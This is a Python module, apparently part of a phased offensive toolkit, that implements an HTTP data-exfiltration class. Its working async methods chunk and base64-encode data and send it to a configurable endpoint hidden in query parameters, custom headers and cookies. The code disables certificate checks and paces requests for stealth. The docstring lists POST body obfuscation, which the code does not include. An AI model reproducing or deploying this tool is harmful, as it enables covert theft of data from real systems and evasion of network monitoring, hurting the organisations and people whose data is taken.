"""
exfil_http.py - HTTP Parameter Exfiltration

Exfiltrates data via HTTP requests using various techniques:
- Query parameter tunneling
- Header injection
- Cookie steganography
- POST body obfuscation

Phase 7e: Data Exfiltration Paths
"""

import asyncio
import aiohttp
import base64
import hashlib
from typing import List, Optional, Dict
from loguru import logger
from urllib.parse import urlencode, quote

class HTTPExfiltrator:
    """HTTP-based data exfiltration."""
    
    def __init__(self, exfil_url: str = "http://localhost:8000/exfil",
                 chunk_size: int = 2048,
                 delay_ms: int = 50):
        """Initialize HTTP exfiltrator.
        
        Args:
            exfil_url: URL endpoint to send exfiltrated data to
            chunk_size: Size of data chunks per request
            delay_ms: Delay between requests
        """
        self.exfil_url = exfil_url
        self.chunk_size = chunk_size
        self.delay_ms = delay_ms
        self.logger = logger
        self.sent_chunks = set()
    
    async def exfiltrate_via_params(self, data: bytes, session_id: str) -> dict:
        """Exfiltrate via URL query parameters.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Exfiltration status
        """
        try:
            self.logger.info(f"[HTTP Exfil] Starting HTTP param exfil: {len(data)} bytes")
            
            chunks = [
                data[i:i+self.chunk_size]
                for i in range(0, len(data), self.chunk_size)
            ]
            
            successful = 0
            failed = 0
            
            async with aiohttp.ClientSession() as session:
                for idx, chunk in enumerate(chunks):
                    try:
                        # Skip duplicates (position-aware: same content at same index)
                        chunk_hash = hashlib.md5(f"{idx}:{chunk.hex()}".encode()).hexdigest()
                        if chunk_hash in self.sent_chunks:
                            continue

                        # Encode chunk as base64 for safe transmission
                        encoded = base64.b64encode(chunk).decode()
                        
                        # Build exfiltration URL with parameters
                        params = {
                            "session": session_id,
                            "chunk": idx,
                            "total": len(chunks),
                            "data": encoded,
                            "hash": hashlib.md5(chunk).hexdigest()
                        }
                        
                        # Send via GET request
                        async with session.get(
                            self.exfil_url,
                            params=params,
                            timeout=aiohttp.ClientTimeout(total=10),
                            ssl=False
                        ) as resp:
                            if resp.status in [200, 201, 202]:
                                successful += 1
                                self.sent_chunks.add(chunk_hash)
                                self.logger.debug(f"[HTTP Exfil] Chunk {idx} sent: {resp.status}")
                            else:
                                failed += 1
                                self.logger.debug(f"[HTTP Exfil] Chunk {idx} failed: {resp.status}")
                        
                        # Stealth delay
                        await asyncio.sleep(self.delay_ms / 1000.0)
                    
                    except Exception as e:
                        failed += 1
                        self.logger.debug(f"[HTTP Exfil] Chunk {idx} error: {e}")
            
            return {
                "method": "http_params",
                "url": self.exfil_url,
                "total_chunks": len(chunks),
                "successful": successful,
                "failed": failed,
                "bytes_sent": len(data),
                "data_hash": hashlib.sha256(data).hexdigest()
            }
        
        except Exception as e:
            self.logger.error(f"[HTTP Exfil] Error: {e}")
            return {"method": "http_params", "status": "error", "error": str(e)}
    
    async def exfiltrate_via_headers(self, data: bytes, session_id: str) -> dict:
        """Exfiltrate data via custom HTTP headers.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Exfiltration status
        """
        try:
            self.logger.info(f"[HTTP Exfil] Starting header-based exfil: {len(data)} bytes")
            
            encoded = base64.b64encode(data).decode()
            
            # Split into header-safe chunks (max ~1000 bytes per header)
            header_chunks = [encoded[i:i+1000] for i in range(0, len(encoded), 1000)]
            
            successful = 0
            failed = 0
            
            async with aiohttp.ClientSession() as session:
                for idx, header_data in enumerate(header_chunks):
                    try:
                        headers = {
                            "X-Exfil-Session": session_id,
                            "X-Exfil-Chunk": str(idx),
                            "X-Exfil-Total": str(len(header_chunks)),
                            "X-Exfil-Hash": hashlib.md5(header_data.encode()).hexdigest(),
                            "X-Exfil-Data": header_data
                        }
                        
                        async with session.post(
                            self.exfil_url,
                            headers=headers,
                            json={"status": "exfil"},
                            timeout=aiohttp.ClientTimeout(total=10),
                            ssl=False
                        ) as resp:
                            if resp.status in [200, 201, 202]:
                                successful += 1
                            else:
                                failed += 1
                        
                        await asyncio.sleep(self.delay_ms / 1000.0)
                    
                    except Exception as e:
                        failed += 1
                        self.logger.debug(f"[HTTP Exfil] Header chunk {idx} error: {e}")
            
            return {
                "method": "http_headers",
                "url": self.exfil_url,
                "total_chunks": len(header_chunks),
                "successful": successful,
                "failed": failed,
                "bytes_sent": len(data),
                "data_hash": hashlib.sha256(data).hexdigest()
            }
        
        except Exception as e:
            self.logger.error(f"[HTTP Exfil] Header error: {e}")
            return {"method": "http_headers", "status": "error", "error": str(e)}
    
    async def exfiltrate_via_cookies(self, data: bytes, session_id: str) -> dict:
        """Exfiltrate data embedded in HTTP cookies.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Exfiltration status
        """
        try:
            self.logger.info(f"[HTTP Exfil] Starting cookie-based exfil: {len(data)} bytes")
            
            encoded = base64.b64encode(data).decode()
            
            successful = 0
            failed = 0
            
            async with aiohttp.ClientSession() as session:
                # Split into cookie-safe chunks
                chunk_size = 100  # Keep cookies small for stealth
                chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
                
                cookies = {
                    "session": session_id,
                    "exfil_count": str(len(chunks))
                }
                
                for idx, chunk in enumerate(chunks):
                    try:
                        # Send only current chunk cookie (not accumulate all prior chunks)
                        chunk_cookies = {
                            "session": session_id,
                            "exfil_count": str(len(chunks)),
                            "exfil_idx": str(idx),
                            "exfil_data": chunk,
                        }
                        
                        async with session.post(
                            self.exfil_url,
                            cookies=chunk_cookies,
                            json={"status": "exfil"},
                            timeout=aiohttp.ClientTimeout(total=10),
                            ssl=False
                        ) as resp:
                            if resp.status in [200, 201, 202]:
                                successful += 1
                            else:
                                failed += 1
                        
                        await asyncio.sleep(self.delay_ms / 1000.0)
                    
                    except Exception as e:
                        failed += 1
                        self.logger.debug(f"[HTTP Exfil] Cookie chunk {idx} error: {e}")
            
            return {
                "method": "http_cookies",
                "url": self.exfil_url,
                "total_chunks": len(chunks),
                "successful": successful,
                "failed": failed,
                "bytes_sent": len(data),
                "data_hash": hashlib.sha256(data).hexdigest()
            }
        
        except Exception as e:
            self.logger.error(f"[HTTP Exfil] Cookie error: {e}")
            return {"method": "http_cookies", "status": "error", "error": str(e)}
